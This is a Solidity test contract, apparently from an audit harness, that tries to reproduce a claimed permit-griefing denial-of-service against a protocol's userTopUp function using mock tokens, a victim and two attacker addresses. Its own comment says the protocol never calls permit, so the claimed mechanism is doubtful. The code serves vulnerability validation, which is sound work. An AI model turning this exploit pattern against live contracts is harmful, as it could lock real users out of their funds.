// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9111_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address victim = address(0xBEEF);
        address attackerA = address(0xA11);
        address attackerB = address(0xB22);
        _victim(victim);
        _attacker(attackerA);
        _attacker(attackerB);

        mockToken.mint(victim, 1000e18);
        mockToken.mint(attackerA, 1000e18);
        mockToken.mint(attackerB, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(attackerA);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(attackerB);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        bool okBefore = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), 100e18)
        );
        assertTrue(okBefore, "before failed");

        // Attacker A attempts the claimed permit griefing; protocol never calls permit,
        // so this is just a normal state-changing call into the protocol.
        vm.prank(attackerA);
        blueprint.userTopUp(address(mockToken), 100e18);

        vm.prank(victim);
        bool okAfter = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), 200e18)
        );
        assertFalse(okAfter, "DoS did not happen");
    }
}
